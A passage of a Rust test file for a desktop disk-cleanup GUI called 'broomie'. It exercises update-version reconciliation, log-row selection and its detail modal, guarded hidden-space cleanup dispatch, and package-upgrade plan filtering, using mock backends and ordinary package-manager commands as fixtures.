                high_count: 2,
                medium_count: 2,
                low_count: 0,
            },
        )));
    });
    rt.frame(0.0);
    assert!(rt.find("secret-finding-kind-0").is_some());
    assert!(rt.find("secret-finding-kind-1").is_some());
    assert!(rt.find("secret-finding-kind-2").is_some());
    assert!(rt.find("secret-finding-kind-3").is_some());
}

#[test]
fn reconcile_live_update_event_catches_daemon_client_version_skew() {
    let daemon_event = CoreEvent::UpdateCheckReady(Box::new(broomie_core::UpdateCheckResult {
        current_version: "0.4.0".to_string(),
        latest_version: "0.4.0".to_string(),
        update_available: false,
        release_url: "https://github.com/era-oss/broomie/releases/tag/v0.4.0".to_string(),
        asset_name: Some("broomie-gui-aarch64-apple-darwin.tar.xz".to_string()),
        asset_url: Some("https://example.invalid/broomie-gui.tar.xz".to_string()),
        sha256_url: Some("https://example.invalid/broomie-gui.tar.xz.sha256".to_string()),
        notes_excerpt: None,
        checked_at: Some(chrono::Utc::now()),
        from_cache: false,
        next_check_at: Some(chrono::Utc::now() + chrono::Duration::hours(12)),
        assets: Vec::new(),
    }));

    let reconciled = super::tasks::reconcile_live_update_event(daemon_event, "0.3.2");
    let CoreEvent::UpdateCheckReady(res) = reconciled else {
        panic!("expected UpdateCheckReady");
    };
    assert_eq!(res.current_version, "0.3.2");
    assert_eq!(res.latest_version, "0.4.0");
    assert!(
        res.update_available,
        "GUI v0.3.2 connected to daemon v0.4.0 must still report v0.4.0 as available"
    );
}

#[test]
fn headless_error_logs_single_selection_with_persisted_and_identical_entries() {
    use broomie_core::{DiagnosticEntry, DiagnosticLevel};
    use chrono::{Duration as ChronoDuration, Utc};

    let backend = MockCoreBackend::new();
    let mut state = GuiState::new(backend.profile(), backend.config());
    state.section = GuiSection::Logs;
    state.widgets.inspector_pane.set_open(true);

    let ts = Utc::now();
    // Simulate CoreEvent::DiagnosticLogsReady containing multiple persisted log-file rows
    // (all arriving with synthetic id=0), including multiple Warnings and identical timestamps/sources.
    state.apply_event(CoreEvent::DiagnosticLogsReady(vec![
        DiagnosticEntry {
            id: 0,
            timestamp: ts,
            level: DiagnosticLevel::Error,
            source: "broomie_core::safety".to_string(),
            message: "persisted error alpha".to_string(),
            detail: Some("detail-alpha".to_string()),
        },
        DiagnosticEntry {
            id: 0,
            timestamp: ts,
            level: DiagnosticLevel::Warn,
            source: "broomie_gui".to_string(),
            message: "persisted warn beta".to_string(),
            detail: Some("detail-warn-beta".to_string()),
        },
        DiagnosticEntry {
            id: 0,
            timestamp: ts - ChronoDuration::seconds(15),
            level: DiagnosticLevel::Warn,
            source: "broomie_gui".to_string(),
            message: "persisted warn gamma".to_string(),
            detail: Some("detail-warn-gamma".to_string()),
        },
    ]));
    // Also push an older occurrence with the exact same (level, source, message) as alpha
    // beyond the 5s dedup window, also with id=0.
    state.push_diagnostic(
        DiagnosticEntry {
            id: 0,
            timestamp: ts - ChronoDuration::seconds(30),
            level: DiagnosticLevel::Error,
            source: "broomie_core::safety".to_string(),
            message: "persisted error alpha".to_string(),
            detail: Some("detail-alpha-older".to_string()),
        },
        false,
    );
    assert_eq!(state.diagnostic_logs.len(), 4);

    let mut rt = new_headless_runtime(state, (1280.0, 800.0));
    rt.frame(0.0);
    rt.settle_all();
    rt.frame(0.0);

    // Full-width list: Error Logs must not mount the narrow right-hand inspector pane,
    // and the detail modal starts closed until the user clicks a log entry.
    assert!(rt.find("right-inspector-pane").is_none());
    assert!(rt.find("log-detail-dialog").is_none());

    let theme = super::resolve_cached_theme(rt.state.config.theme, true);
    let k = &theme.kit;

    let assert_only_row_selected = |rt: &rune::Runtime<GuiState>, expected_idx: usize| {
        let elements = rt.elements();
        let mut seen = 0usize;
        for idx in 0..rt.state.diagnostic_logs.len() {
            let key = format!("log-entry-{idx}");
            let el = elements
                .iter()
                .find(|e| e.key.as_deref() == Some(key.as_str()))
                .unwrap_or_else(|| panic!("missing {key}"));
            seen += 1;
            if idx == expected_idx {
                assert_eq!(el.fill, k.c.layer_02, "{key} should have selected fill");
                assert_eq!(
                    el.border_color,
                    Some(k.c.border_focus),
                    "{key} should have selected focus border"
                );
            } else {
                assert_eq!(el.fill, k.c.layer_01, "{key} must not have selected fill");
                assert_eq!(
                    el.border_color,
                    Some(k.c.border_muted),
                    "{key} must not have selected border"
                );
            }
        }
        assert_eq!(seen, rt.state.diagnostic_logs.len());
    };

    // Click row 2 (persisted warn gamma) and assert ONLY row 2 is highlighted and the
    // spacious Detail Modal opens with row 2's details.
    let (x2, y2) = rt.find("log-entry-2").expect("log-entry-2");
    rt.pointer_down(x2, y2);
    rt.pointer_up(x2, y2);
    rt.frame(0.0);
    rt.settle_all();
    rt.frame(0.0);

    assert_only_row_selected(&rt, 2);
    assert!(rt.state.log_detail_modal_open);
    let modal_el = rt
        .elements()
        .into_iter()
        .find(|e| e.key.as_deref() == Some("log-detail-dialog"))
        .expect("log-detail-dialog open");
    assert!(
        modal_el.rect[2] >= 700.0,
        "detail modal should be spacious (>= 700pt wide), got {:.1}",
        modal_el.rect[2]
    );
    assert!(rt.find("log-detail-panel").is_some());
    assert!(rt.find("log-bug-report-preview").is_some());
    assert!(rt.find("log-copy-bug-report-btn").is_some());
    assert_eq!(
        rt.state.selected_diagnostic().map(|e| e.message.as_str()),
        Some("persisted warn gamma")
    );
    let preview_text: String = rt
        .elements()
        .iter()
        .filter_map(|e| e.text.as_deref())
        .collect::<Vec<_>>()
        .join("\n");
    assert!(preview_text.contains("detail-warn-gamma"));
    assert!(!preview_text.contains("detail-warn-beta"));

    // Close the detail modal via its Close button; returns to list with ONLY row 2 still selected.
    let (cx, cy) = rt
        .find("log-detail-close-btn")
        .expect("log-detail-close-btn");
    rt.pointer_down(cx, cy);
    rt.pointer_up(cx, cy);
    rt.frame(0.0);
    rt.settle_all();
    rt.frame(0.0);

    assert!(!rt.state.log_detail_modal_open);
    assert!(rt.find("log-detail-dialog").is_none());
    assert_only_row_selected(&rt, 2);

    // Click row 3 (older duplicate message alpha) and assert ONLY row 3 is selected and modal opens.
    let (x3, y3) = rt.find("log-entry-3").expect("log-entry-3");
    rt.pointer_down(x3, y3);
    rt.pointer_up(x3, y3);
    rt.frame(0.0);
    rt.settle_all();
    rt.frame(0.0);

    assert_only_row_selected(&rt, 3);
    assert!(rt.state.log_detail_modal_open);
    assert_eq!(
        rt.state
            .selected_diagnostic()
            .and_then(|e| e.detail.as_deref()),
        Some("detail-alpha-older")
    );

    // Arriving new log shifts rows down, while selection stays pinned to that exact entry (now index 4).
    rt.update(|s, _tx| {
        s.push_diagnostic(
            DiagnosticEntry {
                id: 99,
                timestamp: ts + ChronoDuration::seconds(5),
                level: DiagnosticLevel::Error,
                source: "broomie_daemon".to_string(),
                message: "live arriving error".to_string(),
                detail: None,
            },
            false,
        );
    });
    rt.frame(0.0);
    rt.settle_all();
    rt.frame(0.0);

    assert_only_row_selected(&rt, 4);
    assert_eq!(
        rt.state
            .selected_diagnostic()
            .and_then(|e| e.detail.as_deref()),
        Some("detail-alpha-older")
    );

    // Escape closes the detail modal while preserving single selection.
    rt.key(rune::KeyEvent {
        key: rune::Key::Escape,
        mods: rune::Mods::default(),
    });
    rt.frame(0.0);
    rt.settle_all();
    rt.frame(0.0);
    assert!(!rt.state.log_detail_modal_open);
    assert!(rt.find("log-detail-dialog").is_none());
    assert_only_row_selected(&rt, 4);

    // Filter Warnings explicitly and verify clicking Warning #1 highlights ONLY Warning #1.
    let (wx, wy) = rt.find("log-filter-warnings").expect("log-filter-warnings");
    rt.pointer_down(wx, wy);
    rt.pointer_up(wx, wy);
    rt.frame(0.0);
    rt.settle_all();
    rt.frame(0.0);

    let (w0x, w0y) = rt.find("log-entry-1").expect("warning row 1");
    rt.pointer_down(w0x, w0y);
    rt.pointer_up(w0x, w0y);
    rt.frame(0.0);
    rt.settle_all();
    rt.frame(0.0);

    assert!(rt.state.log_detail_modal_open);
    assert_eq!(
        rt.state.selected_diagnostic().map(|e| e.message.as_str()),
        Some("persisted warn gamma")
    );
    let warn_elems = rt.elements();
    let warn_0 = warn_elems
        .iter()
        .find(|e| e.key.as_deref() == Some("log-entry-0"))
        .expect("warning 0");
    let warn_1 = warn_elems
        .iter()
        .find(|e| e.key.as_deref() == Some("log-entry-1"))
        .expect("warning 1");
    assert_eq!(warn_0.fill, k.c.layer_01);
    assert_eq!(warn_0.border_color, Some(k.c.border_muted));
    assert_eq!(warn_1.fill, k.c.layer_02);
    assert_eq!(warn_1.border_color, Some(k.c.border_focus));
}

#[tokio::test]
#[allow(clippy::expect_used)]
async fn hidden_space_insight_live_dispatch_guards_busy_slot_and_refreshes_on_success() {
    use std::sync::Mutex;
    use std::time::{Duration, Instant};

    use broomie_core::analyzer::{HiddenSpaceInsight, LargeOldFilter};
    use broomie_core::{HiddenSpaceInsightAction, HiddenSpaceInsightCleanResult};
    use rune::{Env, Runtime};
    use tokio::sync::Notify;

    use super::dispatch::dispatch_live;
    use super::tray_poll::RuneAppState;
    use crate::state::GuiAction;

    struct RecordingCoreBackend {
        inner: MockCoreBackend,
        commands: Arc<Mutex<Vec<CoreCommand>>>,
        notify: Arc<Notify>,
    }

    impl CoreBackend for RecordingCoreBackend {
        fn execute<'life0, 'async_trait>(
            &'life0 self,
            cmd: CoreCommand,
            events: mpsc::Sender<CoreEvent>,
            cancel: CancellationToken,
        ) -> std::pin::Pin<
            Box<dyn std::future::Future<Output = Result<(), BroomieError>> + Send + 'async_trait>,
        >
        where
            'life0: 'async_trait,
            Self: 'async_trait,
        {
            if let Ok(mut log) = self.commands.lock() {
                log.push(cmd.clone());
            }
            self.notify.notify_waiters();
            self.inner.execute(cmd, events, cancel)
        }

        fn profile(&self) -> broomie_core::platform::PlatformProfile {
            self.inner.profile()
        }

        fn config(&self) -> broomie_core::BroomieConfig {
            self.inner.config()
        }

        fn paths(&self) -> broomie_core::platform::StandardPaths {
            self.inner.paths()
        }
    }

    let recorded = Arc::new(Mutex::new(Vec::new()));
    let notify = Arc::new(Notify::new());
    let backend: Arc<dyn CoreBackend> = Arc::new(RecordingCoreBackend {
        inner: MockCoreBackend::new(),
        commands: Arc::clone(&recorded),
        notify: Arc::clone(&notify),
    });

    // 1. Slot cancellation resets hidden_insight_running cleanly.
    let mut cancel_gui = GuiState::from_backend(backend.as_ref());
    cancel_gui.hidden_insight_running = Some("docker_data".to_string());
    on_slot_cancelled(&mut cancel_gui, TaskSlot::DiskInsightCleanup);
    assert!(cancel_gui.hidden_insight_running.is_none());

    // 2. Construct live RuneAppState wrapped in headless Runtime so dispatch_live receives real Tx.
    let mut gui = GuiState::from_backend(backend.as_ref());
    gui.section = GuiSection::Disk;
    gui.disk_root = PathBuf::from("/tmp/broomie-disk-root");
    gui.hidden_space_insights = vec![
        HiddenSpaceInsight {
            id: "xcode_simulators".to_string(),
            label: "Xcode Simulators".to_string(),
            path: PathBuf::from("/tmp/Sim"),
            size_bytes: 4_000,
            hint: "xcrun simctl delete unavailable".to_string(),
        },
        HiddenSpaceInsight {
            id: "xcode_derived_data".to_string(),
            label: "Xcode DerivedData".to_string(),
            path: PathBuf::from("/tmp/DerivedData"),
            size_bytes: 8_000,
            hint: "Trash DerivedData".to_string(),
        },
        HiddenSpaceInsight {
            id: "old_downloads_90d".to_string(),
            label: "Downloads (90d+ old)".to_string(),
            path: PathBuf::from("/tmp/Downloads"),
            size_bytes: 2_000,
            hint: "Review old files".to_string(),
        },
    ];

    let spec = AppSpec::new(
        "test-insights",
        (1280.0, 900.0),
        || unreachable!(),
        view_app_state,
    );
    let app = App::new(spec);
    let app_handle = app.handle();
    let app_state = RuneAppState {
        gui,
        backend: Arc::clone(&backend),
        rt_handle: tokio::runtime::Handle::current(),
        tasks: GuiTaskManager::new(
            tokio::runtime::Handle::current(),
            Arc::clone(&backend),
            app_handle.clone(),
            Arc::new(AtomicU64::new(0)),
        ),
        home_dir: PathBuf::from("/tmp/home"),
        tray: None,
        tray_rx: None,
        last_tray_fingerprint: None,
        window_visible: false,
        popup_menu: None,
        field_menu: None,
        last_live_poll: Instant::now(),
        last_tray_poll: Instant::now(),
        last_auto_fetched_snapshot: None,
        last_auto_fetched_source: None,
        app_handle,
    };

    let mut rt = Runtime::new(
        app_state,
        view_app_state,
        (1280.0, 900.0),
        Env::new(true, 1.0),
    );

    // Request -> Cancel must leave command log empty.
    rt.update(|s, tx| {
        dispatch_live(s, tx, GuiAction::RequestCleanHiddenSpaceInsight(0));
        assert!(s.gui.confirm_modal.is_some());
        dispatch_live(s, tx, GuiAction::ConfirmModalCancel);
        assert!(s.gui.confirm_modal.is_none());
    });
    assert!(recorded.lock().expect("lock").is_empty());

    // Request -> Confirm dispatches RunHiddenSpaceInsightCleanup on TaskSlot::DiskInsightCleanup.
    rt.update(|s, tx| {
        dispatch_live(s, tx, GuiAction::RequestCleanHiddenSpaceInsight(0));
        dispatch_live(s, tx, GuiAction::ConfirmModalExecute);
        assert_eq!(
            s.gui.hidden_insight_running.as_deref(),
            Some("xcode_simulators")
        );
        assert!(s.tasks.slots.contains_key(&TaskSlot::DiskInsightCleanup));

        // Second request while running must be blocked without spawning another command.
        dispatch_live(s, tx, GuiAction::RequestCleanHiddenSpaceInsight(1));
        assert!(s.gui.confirm_modal.is_none());
        assert!(s.gui.toasts.iter().any(|t| t.level == GuiToastLevel::Warn));
    });

    tokio::time::timeout(Duration::from_secs(2), async {
        loop {
            if !recorded.lock().expect("lock").is_empty() {
                break;
            }
            notify.notified().await;
        }
    })
    .await
    .expect("RunHiddenSpaceInsightCleanup reached backend");

    {
        let cmds = recorded.lock().expect("lock");
        assert!(matches!(
            cmds.as_slice(),
            [CoreCommand::RunHiddenSpaceInsightCleanup {
                insight_id,
                action: HiddenSpaceInsightAction::PruneUnavailableSimulators,
            }] if insight_id == "xcode_simulators"
        ));
    }

    // Double-ConfirmExecute while running must also reject without touching backend.
    rt.update(|s, tx| {
        s.gui.confirm_modal = Some(crate::state::GuiConfirmModal {
            title: "dup".to_string(),
            message: "dup".to_string(),
            is_danger: false,
            requires_checkbox: false,
            danger_acknowledged: false,
            item_count: 1,
            total_bytes: 1,
            mode: None,
            action: GuiConfirmAction::RunHiddenSpaceInsightCleanup {
                insight_id: "xcode_derived_data".to_string(),
                label: "Xcode DerivedData".to_string(),
                path: PathBuf::from("/tmp/DerivedData"),
                size_bytes: 8_000,
                action: HiddenSpaceInsightAction::TrashXcodeDerivedData,
                command_display: "Move to Trash: /tmp/DerivedData".to_string(),
                impact_summary: "test".to_string(),
            },
        });
        dispatch_live(s, tx, GuiAction::ConfirmModalExecute);
        assert_eq!(
            s.gui.hidden_insight_running.as_deref(),
            Some("xcode_simulators")
        );
    });
    tokio::task::yield_now().await;
    assert_eq!(recorded.lock().expect("lock").len(), 1);

    // Success outcome enables refresh_disk_insights_and_usage -> spawns ListHiddenSpaceInsights + ScanDisk + InspectVolumeSpaceBreakdown.
    recorded.lock().expect("lock").clear();
    rt.update(|s, _tx| {
        s.gui.apply_event(CoreEvent::HiddenSpaceInsightCleaned(
            HiddenSpaceInsightCleanResult {
                insight_id: "xcode_simulators".to_string(),
                action: HiddenSpaceInsightAction::PruneUnavailableSimulators,
                command_display: "xcrun simctl delete unavailable".to_string(),
                succeeded: true,
                exit_code: Some(0),
                stdout: "done".to_string(),
                stderr: String::new(),
                reclaimed_bytes: 0,
                error: None,
            },
        ));
        assert!(
            s.gui
                .last_hidden_insight_result
                .as_ref()
                .is_some_and(|r| r.succeeded)
        );
        s.refresh_disk_insights_and_usage();
        assert!(s.tasks.slots.contains_key(&TaskSlot::DiskTree));
    });

    tokio::time::timeout(Duration::from_secs(2), async {
        loop {
            if recorded.lock().expect("lock").len() >= 3 {
                break;
            }
            notify.notified().await;
        }
    })
    .await
    .expect("refresh_disk_insights_and_usage commands dispatched");

    {
        let cmds = recorded.lock().expect("lock");
        assert!(matches!(
            cmds.as_slice(),
            [
                CoreCommand::ListHiddenSpaceInsights,
                CoreCommand::ScanDisk {
                    root: r1,
                    max_depth: Some(3),
                },
                CoreCommand::InspectVolumeSpaceBreakdown {
                    root: r2,
                    scanned_bytes: 0,
                    cloud_apparent_bytes: 0,
                }
            ] if r1 == &PathBuf::from("/tmp/broomie-disk-root")
                && r2 == &PathBuf::from("/tmp/broomie-disk-root")
        ));
    }

    // ReviewHiddenSpaceInsight dispatches FindLargeOld with 90-day filter on TaskSlot::LargeFiles.
    recorded.lock().expect("lock").clear();
    rt.update(|s, tx| {
        dispatch_live(s, tx, GuiAction::ReviewHiddenSpaceInsight(2));
        assert_eq!(s.gui.disk_subview, DiskSubView::LargeOld);
        assert!(s.tasks.slots.contains_key(&TaskSlot::LargeFiles));
    });

    tokio::time::timeout(Duration::from_secs(2), async {
        loop {
            if !recorded.lock().expect("lock").is_empty() {
                break;
            }
            notify.notified().await;
        }
    })
    .await
    .expect("FindLargeOld dispatched for ReviewHiddenSpaceInsight");

    {
        let cmds = recorded.lock().expect("lock");
        assert!(matches!(
            cmds.as_slice(),
            [CoreCommand::FindLargeOld {
                root,
                filter: LargeOldFilter {
                    min_size_bytes: 0,
                    min_age_days: Some(90),
                    top: 100,
                },
            }] if root == &PathBuf::from("/tmp/Downloads")
        ));
    }
}

#[test]
fn universal_upgrade_gui_filters_dev_and_os_managers_cleanly() {
    use broomie_core::analyzer::{
        UniversalUpgradeCandidate, UpgradeDecision, UpgradePlan, UpgradePlanItem, UpgradePolicy,
    };
    use chrono::Utc;

    let backend = MockCoreBackend::new();
    let mut state = GuiState::new(backend.profile(), backend.config());
    state.section = GuiSection::AppsStartup;
    state.apps_subview = crate::state::AppsSubView::Outdated;
    state.config.lang = broomie_i18n::Language::Vi;
    state.apply_event(CoreEvent::UniversalUpgradePlanReady(Box::new(
        UpgradePlan {
            generated_at: Utc::now(),
            policy: UpgradePolicy::default(),
            checked_managers: vec![
                "brew".into(),
                "bun".into(),
                "npm".into(),
                "yarn".into(),
                "go".into(),
                "rustup".into(),
            ],
            items: vec![
                UpgradePlanItem {
                    candidate: UniversalUpgradeCandidate {
                        manager: "brew".into(),
                        name: "ripgrep".into(),
                        current_version: "14.1.0".into(),
                        latest_version: "14.1.1".into(),
                        update_command: "brew upgrade ripgrep".into(),
                        argv: vec!["brew".into(), "upgrade".into(), "ripgrep".into()],
                        released_at: None,
                        release_notes_url: None,
                        requires_elevation: false,
                    },
                    decision: UpgradeDecision::Ready,
                },
                UpgradePlanItem {
                    candidate: UniversalUpgradeCandidate {
                        manager: "bun".into(),
                        name: "@j178/prek".into(),
                        current_version: "0.5.9".into(),
                        latest_version: "0.6.0".into(),
                        update_command: "bun update -g --latest @j178/prek".into(),
                        argv: vec![
                            "bun".into(),
                            "update".into(),
                            "-g".into(),
                            "--latest".into(),
                            "@j178/prek".into(),
                        ],
                        released_at: None,
                        release_notes_url: None,
                        requires_elevation: false,
                    },
                    decision: UpgradeDecision::Ready,
                },
                UpgradePlanItem {
                    candidate: UniversalUpgradeCandidate {
                        manager: "go".into(),
                        name: "golang.org/x/tools/gopls".into(),
                        current_version: "v0.16.1".into(),
                        latest_version: "v0.17.0".into(),
                        update_command: "go install golang.org/x/tools/gopls@latest".into(),
                        argv: vec![
                            "go".into(),
                            "install".into(),
                            "golang.org/x/tools/gopls@latest".into(),
                        ],
                        released_at: None,
                        release_notes_url: None,
                        requires_elevation: false,
                    },
                    decision: UpgradeDecision::Ready,
                },
            ],
            ready_count: 3,
            skipped_pinned_count: 0,
            skipped_cooldown_count: 0,
            manual_only_count: 0,
        },
    )));
    let mut rt = new_headless_runtime(state, (1280.0, 1600.0));
    rt.frame(0.0);

    assert!(rt.find("outdated-manager-filters").is_some());
    assert!(rt.find("outdated-filter-all").is_some());
    assert!(rt.find("outdated-filter-cat-os").is_some());
    assert!(rt.find("outdated-filter-cat-dev").is_some());
    assert!(rt.find("outdated-filter-bun").is_some());
    assert!(rt.find("outdated-filter-go").is_some());
    assert!(rt.find("upgrade-checked-managers-row").is_some());
    assert!(rt.find("upgrade-plan-item-2").is_some());

    // Filter to Dev & Languages: only bun + go items remain (2 items), ready_count == 2
    let (dx, dy) = rt.find("outdated-filter-cat-dev").expect("dev filter chip");
    rt.pointer_down(dx, dy);
    rt.pointer_up(dx, dy);
    rt.frame(0.0);
    assert_eq!(rt.state.outdated_manager_filter.as_deref(), Some("cat:dev"));
    let dev_scoped = rt
        .state
        .filtered_universal_upgrade_plan()
        .expect("scoped plan");
    assert_eq!(dev_scoped.items.len(), 2);
    assert_eq!(dev_scoped.ready_count, 2);
    assert!(rt.find("upgrade-plan-item-1").is_some());
    assert!(rt.find("upgrade-plan-item-2").is_none());

    // Filter to Bun specifically -> Apply Ready modal only includes 1 bun item
    let (bx, by) = rt.find("outdated-filter-bun").expect("bun filter chip");
    rt.pointer_down(bx, by);
    rt.pointer_up(bx, by);
    rt.frame(0.0);
    let (ax, ay) = rt.find("upgrade-apply-ready-btn").expect("apply btn");
    rt.pointer_down(ax, ay);
    rt.pointer_up(ax, ay);
    rt.frame(0.0);
    match rt.state.confirm_modal.as_ref().map(|m| &m.action) {
        Some(GuiConfirmAction::ApplyUniversalUpgrade {
            plan,
            dry_run: false,
        }) => {
            assert_eq!(plan.items.len(), 1);
            assert_eq!(plan.items[0].candidate.manager, "bun");
            assert_eq!(plan.ready_count, 1);
        }
        other => panic!("unexpected confirm modal action: {other:?}"),
    }
}
